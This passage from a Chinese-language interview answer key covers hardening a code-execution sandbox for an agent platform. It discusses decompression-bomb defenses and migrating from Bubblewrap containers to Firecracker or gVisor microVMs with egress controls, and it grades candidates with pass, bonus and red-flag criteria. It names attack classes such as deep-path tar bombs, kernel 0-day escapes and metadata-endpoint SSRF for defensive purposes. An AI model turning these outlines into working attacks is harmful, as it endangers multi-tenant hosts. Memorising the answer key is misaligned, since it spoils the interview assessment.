    - **防御 2：硬卡路径深度与单路径长度上限**：在 Two-Pass 的 Pass 1 就逐条校验 entry 路径——**目录深度 `depth <= 32`**、单路径长度 `<= 4096`（甚至更严如 `<= 512`）、拒绝 PAX 超大头、拒绝一切软链/硬链/特殊节点。在 Agent Platform 的真实防御测试中，加上 **`depth <= 32`** 与流式边界后，这个 **178 字节原本分配 69 MiB** 的恶意 `.tar.gz` 在微秒级、极低固定内存下被直接拒绝！
    - **防御 3：杜绝 `io.ReadAll`，全程固定缓冲区流式拷贝**：Pass 1 与 Pass 2 全部使用固定大小缓冲区（如 32 KiB）流式读，单次解压的堆内存占用与压缩包内部结构解耦，彻底变成 $O(1)$ 常数级内存（仅随上限受控的回滚路径数线性封顶）。
    - **防御 4：合理配置 `GOMEMLIMIT` 与回归炸弹用例入 CI**：把该 178 字节样本脱敏构造为回归单测（assert 拒绝报错且 `testing.AllocsPerRun` / `MemStats` 峰值远低于安全线），永防回归。
- **及格线 / 加分 / 红旗**：
  - **及格线**：知道小体积 gzip 因重复度极高可膨胀出巨量数据或海量 tar entry，给出 `io.LimitReader` 限总解压字节、限文件数、限单文件大小、严禁 `io.ReadAll` 的流式方案。
  - **加分**：能指出“超深目录路径 / 超大 PAX 头 / 重复 512B tar header”导致的非正文数据内存放大（给出 `depth <= 32` 拦截 178B 分配 69MB 的硬核实战案例），并把恶意构造样本固化进单测。
  - **红旗**：只想着“把 `inputs` 容器的 `limits.memory` 从 64MiB 调大到 2GiB 就好了”（治标不治本，攻击者加 50 字节就能再炸穿 2GiB）。

---

## 2.5 开放加餐

**Q2.20【开放·L4·架构】如果把当前面向单机/私有 K8s 的 Bubblewrap 沙箱体系，迁移到公有云多租户 SaaS 平台（运行完全不可信的外部用户代码），内核隔离边界该如何演进？**

- **讨论框架（从共享内核到硬件隔离的演进路线）**：
  1. **先把本质风险讲透：为什么 Bubblewrap + K8s Pod 在公有云陌生人代码场景下不够？**
     - Bubblewrap 和普通容器不管套多少层 Namespace、User Namespace、seccomp、AppArmor，**所有租户最终共享同一个宿主机 Linux 内核**。
     - 面向内部团队或受控私有部署时，这层纵深防御配合无网/无密钥工具池足够稳健；但放到公有云多租户 SaaS，攻击者可以直接上传编译好的 ELF 恶意程序，专门利用最新的 Linux 内核 0-day（如 `io_uring`、`nf_tables`、eBPF、文件系统挂载漏洞）提权突破容器边界，一旦打穿就能横向读取同宿主机上其他租户的内存、代码和凭据，甚至攻击云厂商元数据服务（`169.254.169.254`）。
  2. **四层演进架构（安全边界升级，同时保住 Agent 需要的低延迟体验）**：
     - **演进 1：执行底座替换为硬件虚拟化 microVM（Firecracker / Kata Containers / Cloud Hypervisor）**
       - 每个租户会话或任务独享一个极简 Guest Linux 内核 + KVM 硬件虚拟化边界。哪怕 Guest 内核被 0-day 彻底打穿，攻击者也只能困在单个 microVM 里，面对的只是宿主机侧用 Rust 写的极窄 VMM virtio 设备面（攻击面比 Linux 几百个 syscall 小两个数量级）。
       - **保延迟关键：Warm Pool + VM Snapshot 恢复**。纯冷启动 Firecracker 约 100–150 ms（带完整用户镜像启动可能更慢），通过预热空槽池（Warm Pool）+ 内存/磁盘快照恢复（Snapshot Restore + Copy-on-Write overlay），可以把分配延迟压到几十毫秒级，逼近容器体验。
       - **过渡方案（若无裸金属/不支持嵌套 KVM）**：在普通云节点上先切 **gVisor（`runsc`）** 作为用户态内核隔离层，等业务量级撑起裸金属节点池后再切 Firecracker/Kata。
     - **演进 2：保留已有的纵深设计（不是推倒重来，而是换底座）**
       - **三层分层思想依然适用**：在每个租户独占的 microVM **内部**，依然可以复用现有的 Bubblewrap 三层隔离 + 读写分离工具池复用！这样既用外层 microVM 守住了“跨租户物理强隔离”，又用内层常驻工具池守住了“单租户内 30 轮检索 1.17s / 热调用 P50 3.5ms”的极致吞吐——外重内轻，各干各的活。
       - **凭据外置架构天然适配**：现有架构里真实的 LLM 供应商 Key 永远不进沙箱，只留控制面/`llm-gateway` 代理签发短命 scoped token，迁到公有云 SaaS 时这条零信任底座完全无缝延续。
     - **演进 3：网络与出站零信任升级（防 SSRF / 矿机 / 肉鸡）**
       - 彻底封死云元数据端点（`169.254.169.254`）与所有内网私网段（RFC1918 / 控制面 CIDR）；
       - 出站流量全部经由租户隔离的显式透明出站代理（Egress Proxy）做域名白名单、TLS SNI 审计、带宽与并发连接限速，防免费/试用账号被撸去当挖矿机或 DDoS 肉鸡。
     - **演进 4：存储与算力防“吵闹邻居（Noisy Neighbor）”**
       - 为每个 microVM 的虚拟块设备配严格 IOPS/吞吐限流（Firecracker 原生支持令牌桶限速）、独立稀疏卷配额防写满宿主机盘、以及细粒度 CPU credit 限制与空闲自动休眠快照（Suspend-to-Disk），把多租户单位成本打下来。
- **追问链**：
  - **追问 1**：Firecracker 做 Snapshot 恢复有个非常经典的隐形安全坑，你知道是什么吗？
    - 思路：**熵池（RNG）与网络/时钟状态克隆冲突**！如果从同一个母快照同时恢复出 100 台 microVM，如果不通过 `virtio-rng` 及时重种随机熵池并刷新 UUID/TCP 初始序列号/TLS 会话状态，多台 VM 可能在启动初期生成相同的随机数甚至加密 nonce！生产用 Snapshot 必须配合 `VMGENID` 通知 Guest 内核在恢复瞬间立刻重混 CSPRNG 熵池。
  - **追问 2**：多租户 SaaS 下，镜像分发和冷启动怎么避免每个 microVM 都拷贝几百 MB 磁盘镜像？
    - 思路：底层只读基座镜像走只读共享 ext4/squashfs/EROFS 块设备，叠加租户级轻量 Copy-on-Write 可写层（DeviceMapper thin-provisioning 或 overlayfs）以及按需页加载（UFFD / FUSE / Nydus 惰性拉取），让 171 MiB 基座在单台裸金属上高密复用数百个 microVM 而不翻倍吃磁盘和内存。
- **及格线 / 加分 / 红旗**：
  - **及格线**：指出共享内核在公有云不可信多租户下的 0-day 穿透风险，提出演进到 Firecracker/Kata（裸金属 KVM）或 gVisor（无 KVM 过渡），并配套快照预热池与出站 Egress 管控（封 `169.254.169.254`）。
  - **加分**：提出“**外层 microVM 隔租户 + 内层保留 bwrap 工具池复用保毫秒级热调用**”的组合架构（避免推倒重来），且能点出 Snapshot 恢复的 `VMGENID` 随机数熵池重种坑与 CoW 只读共享基座优化。
  - **红旗**：以为在公有云多租户里只要把 seccomp 规则写全一点、或者多加几个 K8s Namespace 就足够隔离完全不可信的陌生人代码。
